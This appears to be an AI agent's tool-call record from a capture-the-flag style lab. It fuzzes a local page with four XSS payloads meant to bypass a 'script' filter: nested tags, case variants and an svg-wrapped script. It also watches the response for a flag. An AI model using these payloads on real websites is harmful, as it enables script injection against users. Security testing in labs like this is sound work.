# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"测试嵌套标签与大小写变体绕过 script 过滤","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"max-requests":4,"query":{"name":"{{params(p)}}"},"regexp-match":"solution-text|Fail|Congrat|flag|instead of|script","url":"http://127.0.0.1:32848/page","variables":{"p":["\u003cscr\u003cscript\u003eipt\u003ealert('XSS')\u003c/scr\u003c/script\u003eipt\u003e","\u003cScRiPt\u003ealert('XSS')\u003c/sCrIpT\u003e","\u003cSCRIPT\u003ealert('XSS')\u003c/SCRIPT\u003e","\u003csvg\u003e\u003cscript\u003ealert('XSS')\u003c/script\u003e\u003c/svg\u003e"]}},"identifier":"xss_filter_bypass"}
```

